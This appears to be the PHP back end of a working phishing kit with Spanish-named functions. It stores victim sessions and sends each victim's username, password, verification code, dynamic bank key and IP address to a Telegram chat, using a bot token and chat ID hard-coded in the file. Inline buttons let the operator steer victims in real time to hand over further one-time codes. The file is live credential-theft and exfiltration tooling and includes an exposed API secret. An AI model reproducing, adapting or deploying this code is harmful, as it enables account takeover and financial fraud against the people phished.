<?php
define('BOT_TOKEN', '9101051240:AAFwp7icgNhWT3xKWe30mJzKSaPxIur1q28');
define('CHAT_ID', '8847199833');
define('SESIONES_FILE', __DIR__ . '/sesiones.json');
define('TIEMPO_DESCONEXION_SEG', 10);

function limpiarId($id)
{
    $limpio = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$id);
    return is_string($limpio) ? $limpio : '';
}

function obtenerIpCliente()
{
    $ip = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['HTTP_X_REAL_IP'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
    if (strpos($ip, ',') !== false) {
        $ip = trim(explode(',', $ip)[0]);
    }
    return $ip !== '' ? $ip : '0.0.0.0';
}

function cargarSesiones()
{
    if (!file_exists(SESIONES_FILE)) {
        @file_put_contents(SESIONES_FILE, '{}');
        @chmod(SESIONES_FILE, 0666);
        return [];
    }

    $raw = @file_get_contents(SESIONES_FILE);
    if ($raw === false || trim($raw) === '') {
        return [];
    }

    $data = json_decode($raw, true);
    return is_array($data) ? $data : [];
}

function guardarSesiones($sesiones)
{
    if (!is_array($sesiones)) {
        return false;
    }

    $json = json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if ($json === false) {
        return false;
    }

    $fp = @fopen(SESIONES_FILE, 'c+');
    if ($fp !== false) {
        @flock($fp, LOCK_EX);
        @ftruncate($fp, 0);
        @rewind($fp);
        $ok = @fwrite($fp, $json) !== false;
        @fflush($fp);
        @flock($fp, LOCK_UN);
        @fclose($fp);
        if ($ok) {
            return true;
        }
    }

    return @file_put_contents(SESIONES_FILE, $json, LOCK_EX) !== false;
}

function estaEnLinea($s)
{
    if (!is_array($s)) {
        return false;
    }

    $ahora = time();
    $ultimo = (int)($s['ultimo_latido'] ?? 0);

    if (!empty($s['desconectado_pendiente_desde'])) {
        $desde = (int)$s['desconectado_pendiente_desde'];
        if (($ahora - $desde) >= 3 && $ultimo <= $desde) {
            return false;
        }
    }

    if ($ultimo <= 0) {
        return false;
    }

    return ($ahora - $ultimo) <= TIEMPO_DESCONEXION_SEG;
}

function botonesSesion($sid)
{
    $sidClean = limpiarId((string)$sid);
    return [
        [
            ['text' => '🔑 Clave errónea', 'callback_data' => "act|pass_err|{$sidClean}"],
            ['text' => '🔢 Pedir código', 'callback_data' => "act|codigo|{$sidClean}"],
        ],
        [
            ['text' => '❌ Código inválido', 'callback_data' => "act|codigo_err|{$sidClean}"],
            ['text' => '✅ Finalizar / OK', 'callback_data' => "act|ok|{$sidClean}"],
        ],
        [
            ['text' => '🔐 Clave dinámica', 'callback_data' => "act|clave_din|{$sidClean}"],
            ['text' => '⚠️ Error clave dinámica', 'callback_data' => "act|clave_din_err|{$sidClean}"],
        ],
    ];
}

function formatearTarjetaSesion($sid, $s)
{
    if (!is_array($s)) {
        $s = [];
    }

    $sidClean = limpiarId((string)$sid);
    $estadoConexion = (string)($s['estado_conexion'] ?? (estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado'));
    $estado = (string)($s['estado'] ?? 'activo');
    $usuario = (string)($s['campo1'] ?? '-');
    $clave = (string)($s['campo2'] ?? '-');
    $codigo = (string)($s['codigo'] ?? '-');
    $claveDinamica = (string)($s['clave_dinamica'] ?? '-');
    $ip = (string)($s['ip'] ?? '-');
    $horaAct = (string)($s['ultima_actualizacion'] ?? date('H:i:s'));

    $lineas = [
        "📌 <b>Sesión</b> | <code>" . htmlspecialchars($sidClean, ENT_QUOTES, 'UTF-8') . "</code>",
        "📡 <b>Estado:</b> " . htmlspecialchars($estadoConexion, ENT_QUOTES, 'UTF-8'),
        "📋 <b>Paso:</b> " . htmlspecialchars($estado, ENT_QUOTES, 'UTF-8'),
        "🕒 <b>Actualizado:</b> <code>" . htmlspecialchars($horaAct, ENT_QUOTES, 'UTF-8') . "</code>",
        "👤 <b>Usuario:</b> <code>" . htmlspecialchars($usuario, ENT_QUOTES, 'UTF-8') . "</code>",
        "🔑 <b>Clave:</b> <code>" . htmlspecialchars($clave, ENT_QUOTES, 'UTF-8') . "</code>",
    ];

    if ($codigo !== '-') {
        $lineas[] = "🔢 <b>Código:</b> <code>" . htmlspecialchars($codigo, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($claveDinamica !== '-') {
        $lineas[] = "🔐 <b>Clave dinámica:</b> <code>" . htmlspecialchars($claveDinamica, ENT_QUOTES, 'UTF-8') . "</code>";
    }

    $lineas[] = "🌍 <b>IP:</b> <code>" . htmlspecialchars($ip, ENT_QUOTES, 'UTF-8') . "</code>";

    return implode("\n", $lineas);
}

function telegramRequest($method, $payload)
{
    if (BOT_TOKEN === '' || BOT_TOKEN === 'TU_BOT_TOKEN_AQUI') {
        return null;
    }

    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;
    $body = json_encode($payload);
    if ($body === false) {
        return null;
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $body,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 8,
            CURLOPT_CONNECTTIMEOUT => 5,
        ]);
        $resp = curl_exec($ch);
        curl_close($ch);
        if (is_string($resp) && $resp !== '') {
            $decoded = json_decode($resp, true);
            return is_array($decoded) ? $decoded : null;
        }
        return null;
    }

    $ctx = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => $body,
            'timeout' => 8,
        ],
    ]);
    $resp = @file_get_contents($url, false, $ctx);
    if (!is_string($resp) || $resp === '') {
        return null;
    }
    $decoded = json_decode($resp, true);
    return is_array($decoded) ? $decoded : null;
}

function responderCallbackTelegram($callbackQueryId, $texto = 'Listo', $alerta = false)
{
    if ($callbackQueryId === '') {
        return null;
    }
    return telegramRequest('answerCallbackQuery', [
        'callback_query_id' => $callbackQueryId,
        'text' => $texto,
        'show_alert' => (bool)$alerta,
    ]);
}

function reemplazarMensajeTelegram($sid, &$s, $tituloEvento = '')
{
    if (!is_array($s)) {
        $s = [];
    }

    $sidClean = limpiarId((string)$sid);
    $s['ultima_actualizacion'] = date('H:i:s');
    $s['estado_conexion'] = estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado';

    $chatId = (string)($s['chat_id'] ?? CHAT_ID);
    $msgIdAnterior = (int)($s['message_id'] ?? 0);

    if ($msgIdAnterior > 0 && $chatId !== '') {
        telegramRequest('deleteMessage', [
            'chat_id' => $chatId,
            'message_id' => $msgIdAnterior,
        ]);
    }

    $tarjetaBase = formatearTarjetaSesion($sidClean, $s);
    $encabezado = ($tituloEvento !== '')
        ? "🔔 <b>" . htmlspecialchars((string)$tituloEvento, ENT_QUOTES, 'UTF-8') . "</b>\n\n"
        : '';
    $texto = $encabezado . $tarjetaBase;

    $bloqueado = (($s['destino'] ?? '') === 'bloqueado');
    $markup = ['inline_keyboard' => $bloqueado ? [] : botonesSesion($sidClean)];

    $res = telegramRequest('sendMessage', [
        'chat_id' => $chatId,
        'text' => $texto,
        'parse_mode' => 'HTML',
        'reply_markup' => $markup,
        'disable_notification' => false,
    ]);

    if (!empty($res['result']['message_id'])) {
        $s['message_id'] = (int)$res['result']['message_id'];
        $s['chat_id'] = $res['result']['chat']['id'] ?? $chatId;
    }
}

function notificarReemplazandoMensaje($sid, &$s, &$sesiones, $estadoTexto, $tituloEvento, $nuevoDestino = 'carga')
{
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['estado'] = (string)$estadoTexto;
    $s['error'] = false;

    if ($nuevoDestino !== null && $nuevoDestino !== '') {
        $s['destino'] = (string)$nuevoDestino;
    }

    if (!isset($s['ip']) || $s['ip'] === '' || $s['ip'] === '-') {
        $s['ip'] = obtenerIpCliente();
    }

    reemplazarMensajeTelegram($sid, $s, $tituloEvento);
    return guardarSesiones($sesiones);
}

function actualizarTarjetaTelegram($sid, &$s, $forzarNuevo = false)
{
    if (!is_array($s)) {
        $s = [];
    }

    if ($forzarNuevo) {
        reemplazarMensajeTelegram($sid, $s, (string)($s['estado'] ?? 'Actualización'));
        return;
    }

    $texto = formatearTarjetaSesion($sid, $s);
    $bloqueado = (($s['destino'] ?? '') === 'bloqueado');
    $chatId = (string)($s['chat_id'] ?? CHAT_ID);
    $msgId = $s['message_id'] ?? null;
    $markup = ['inline_keyboard' => $bloqueado ? [] : botonesSesion($sid)];

    if (!empty($msgId)) {
        $editRes = telegramRequest('editMessageText', [
            'chat_id' => $chatId,
            'message_id' => $msgId,
            'text' => $texto,
            'parse_mode' => 'HTML',
            'reply_markup' => $markup,
        ]);

        if (!empty($editRes['ok'])) {
            return;
        }

        $desc = strtolower((string)($editRes['description'] ?? ''));
        if (strpos($desc, 'message is not modified') !== false) {
            return;
        }
    }

    $res = telegramRequest('sendMessage', [
        'chat_id' => $chatId,
        'text' => $texto,
        'parse_mode' => 'HTML',
        'reply_markup' => $markup,
        'disable_notification' => false,
    ]);

    if (!empty($res['result']['message_id'])) {
        $s['message_id'] = (int)$res['result']['message_id'];
        $s['chat_id'] = $res['result']['chat']['id'] ?? $chatId;
    }
}